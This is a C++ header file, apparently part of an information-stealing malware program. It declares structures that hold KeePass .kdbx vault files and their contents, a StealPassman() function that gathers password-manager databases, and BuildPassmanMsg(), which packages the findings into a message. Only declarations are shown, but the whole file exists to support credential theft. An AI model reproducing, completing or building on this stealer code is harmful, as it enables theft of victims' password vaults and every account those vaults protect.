#pragma once
#include <string>
#include <vector>
#include <cstdint>

struct PassFile {
    std::string rel;  // "Vaults/KeePass/<file>.kdbx"
    std::vector<uint8_t> data;
};

struct PassmanOut {
    bool found = false;
    long nfiles = 0;
    std::vector<std::string> vaults;  // preview "KeePass: C:\...\db.kdbx (1.2MB)"
    std::vector<PassFile> files;
    std::string summary;
};

PassmanOut StealPassman();
std::string BuildPassmanMsg(const PassmanOut& p);
